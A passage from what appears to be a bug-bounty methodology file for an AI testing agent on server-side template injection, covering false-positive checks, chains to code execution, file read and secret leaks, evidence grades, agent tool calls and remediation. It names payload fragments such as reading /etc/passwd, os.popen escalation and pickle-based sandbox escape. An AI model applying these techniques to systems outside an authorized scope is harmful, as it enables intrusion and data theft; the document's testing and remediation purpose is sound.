| Application arithmetic or formatting | endpoint computes and returns numbers, `49` appears from app logic | send `7*8` and a literal `7*7`; app math does not evaluate template syntax |
| Full reflection of the payload | your string is echoed with `49` inside it | grep the exact payload: if present, nothing was evaluated |
| WAF or proxy rewriting | strips braces and leaves `7*7`, which another layer evaluates | use `{{7*'7'}}`; compare proxy-stripped and direct responses |
| Sanitizer that rejects the payload | 400 or 500 response with your payload in the error | a rejection is not a negative and a filter is not a proof of safety; test the render sink |
| Another service rendering the same text | display name rendered by a marketing or email vendor, not the target app | attribution: which engine and which host produced the output; scope it before filing |
| Cached response from another researcher's probe | marker appears although you never sent it | unique control string, cache-busting query, second clean request |
| Template error text only | error page quotes template source and syntax | error without evaluation is a fingerprint, not impact; continue from S6 |
| `49` from an unrelated id or price in the response | number coincidence | unique arithmetic (`7*8`) and marker echo |

## Chain to Impact

SSTI is rarely the last step; it is the render primitive that turns stored text into host
access. The chain rows below carry the work from evaluation to a filed impact.

| Chain | Steps | Corpus or field basis |
|---|---|---|
| SSTI to RCE | detect in a signup name field, escalate to `os.popen`, read the command output in the email render | Glovo-style email render; Smarty `{php}` in the same render path |
| SSTI to file read | engine built-ins read arbitrary files | ERB `File.read('/etc/passwd')`, FreeMarker `<#include "/etc/passwd">`, Jinja config |
| SSTI to SSRF | engine built-ins make outbound requests | FreeMarker `?url`, SpEL `java.net.URL`, Jinja urllib one-liners |
| SSTI to secret leak | dump application config and environment | Flask `config`, Node `process.env`, Django settings |
| Auth bypass to SSTI to RCE | regex or suffix path bypass reaches an admin template editor | Pentaho `/require.js` bypass reaching Thymeleaf |
| Prototype pollution to SSTI to RCE | pollution sets a compile option read by a `Function()` engine | doT/lodash varname, EJS view options (S12) |
| Filter oracle to SSTI | boolean oracle leaks an admin reset token, login, editor, lodash `_.template` | Strapi `$startsWith` oracle reaching the template editor (`vendor-015`) |
| SSTI to template disclosure | set a delimiter to a non-existent character and read the raw template source | EJS `?delimiter=X` returns template source |
| Sandboxed SSTI to RCE | context object exposes a deserialization method; no sandbox check applies | Pydantic `parse_raw` to `pickle.loads` (`synack-065`) |
| Wordlist filter to RCE | engine character built-ins rebuild the blocked class name | FreeMarker `?lower_abc` (`synack-035`) |
| Shared identity to cross-service SSTI | set a display name once, visit every service that renders it; Google, Microsoft and Meta platforms share one identity service across products | Firebase display name rendered by Google Cloud Console |
| Second-order render to admin | email-rendered payload visible to administrators in a mail client or admin log | email subject and body templating |

Impact ladder, from cheapest to most expensive to prove:

1. Config or environment disclosure, non-secret: low impact unless it yields keys or credentials.
2. Secret disclosure: server keys, database credentials, third-party tokens; validate with
   `validating-credentials` before claiming account access.
3. File read as the service user: state readability bounds.
4. Code execution: own marker echoed by the shell, `id`, hostname; then minimal host proof,
   no destructive commands.
5. Sandbox escape and deserialization: a benign marker object deserialized is a critical
   primitive on its own; execution is a further step.

Do not claim "RCE" from evaluation alone, and do not claim impact from a blocked payload.

## Evidence Bar

| Grade | What you hold | What it supports | What it does not |
|---|---|---|---|
| E1 | reflected payload, literal control | a lead only | no evaluation, no finding |
| E2 | arithmetic pair (49 and 56, control not evaluated) plus engine fingerprint | SSTI as an evaluation vulnerability, medium at best | no capability or impact |
| E3 | E2 plus config/secret/file read with exact bytes | disclosure impact, severity from data classification | no execution |
| E4 | E3 plus unique-marker command output, or sandbox escape to a benign deserialization marker | code execution | sustained access claims |
| E4 blind | stable time delta with control, or collaborator hit bound to the request that fired it | blind execution | impact without the extraction proof |

Before filing: the request that proves evaluation and the request that proves capability are
both captured; the control requests are captured too; the engine and version attribution is
written down; the sink is named (HTTP body, email subject, PDF, admin log). Not proof: a
rendered page, a reflected payload containing `49`, a blocked payload, a stack trace alone,
a client-side DOM change, a canned `id` output that matches a sample.

## Platform Execution Path

- `program_intel` first for scope, host limits and the reporting rules that bound payloads
  and mailbox creation.
- `chain-building` with `vulnclass="ssti"` for the chain skeleton and the proof bar the
  current intent is graded against.
- `obsidra_test_account` for any sink that needs an account or a mailbox: `plan`, `register`,
  `verify`, `email_check`, then `release_lease`. One account per worker; use it for the
  email-rendered and invite flows in S10, never an external mail CLI.
- `traffic_search` (host plus optional URL or `body_contains`), then `traffic_get` or
  `traffic_blob` to read the exact bytes; keep the request that proves evaluation and the
  control. Replay through the capture proxy so the pair is recorded.
- `oob_create` then `oob_hits` only for the blind cases (S7, S8): mint the url, embed it in
  the payload, confirm the hit and quote `remote_addr`, headers and body in the evidence. A
  blind finding without a hit is not proved.
- `browser_session` for admin template editors and SPA-only editor flows; `js_pipeline` when
  the editor route is visible only in the client bundle.
- `record_fact` for the fingerprint, the negative controls and the capability result, with
  `confidence` `observed` or `inferred`; one fact per intent, evidence line quoted.
- `report_finding` with `vulnclass` ssti, the endpoint and parameter in the name, the render
  sink named in the description, and impact bounded to what the marker actually showed;
  `bind_finding_traffic` binds the proof, baseline and verification traffic to the finding
  (roles `proof`, `baseline`, `verification`).

## Remediation

Do not build template source from user input. Pass user text as template context and let the
engine escape it; keep templates constant and precompiled. If users must edit templates,
restrict it to a trusted role, render in a sandbox with an allowlist of attributes and
callables, and validate the compiled result, not the input string. Disable unused engine
built-ins and dangerous classes, patch the engine (EJS 3.1.7 for CVE-2022-29078 and the
FreeMarker Execute blacklist for 2.3.30), and never pass request-derived option objects into
the compiler. For sandboxed rendering, audit the context objects: the sandbox checks names,
the context decides capabilities.

## Corpus Basis

- `synack-035`, https://www.synack.com/exploits-explained/exploits-explained-discovering-a-server-side-template-injection-vuln-in-freemarker/
  : admin email template rendered by FreeMarker; wordlist validator blocked the obvious
  payload; `?lower_abc`/`?upper_abc` built-ins rebuilt the class name from integers; the
  editor appeared inert while the sent-email log rendered the result. This is M2, M6, M8 and
  S6c.
- `synack-065`, https://www.synack.com/exploits-explained/jinja2-sandbox-escape-pydantic-parse-raw/
  : Jinja2 SandboxedEnvironment is name-based, not capability-based; a Pydantic model in the
  context reached `parse_raw` and `pickle.loads`; `.__class__` rendering empty was the sandbox
  working, not proof of safety. This is M7 and S6b.
- `vendor-015`, https://bishopfox.com/blog/cve-2026-27886-unauthenticated-boolean-oracle-exfiltration-of-administrator-secrets-in-strapi
  : boolean oracle extracted an admin reset token, then the admin template editor, then a
  lodash `_.template` render. This is the filter-oracle row in Chain to Impact.

## See Also

- `client-side-template-injection`: same delimiters, browser execution, different proof.
- `expression-language-injection`: SpEL, OGNL, JSP EL and Thymeleaf expression sinks.
- `command-injection`: shell-level proof once the engine reaches a process call.
- `blind-oracle-harness`: extraction once a time or boolean channel is calibrated.
- `oast-out-of-band`: collaborator mechanics for S8.
- `class-evidence-gate`, `finding-report-writing`: grades and report shape for the artifact.
- `chain-building`: when SSTI is one hop in a longer chain.
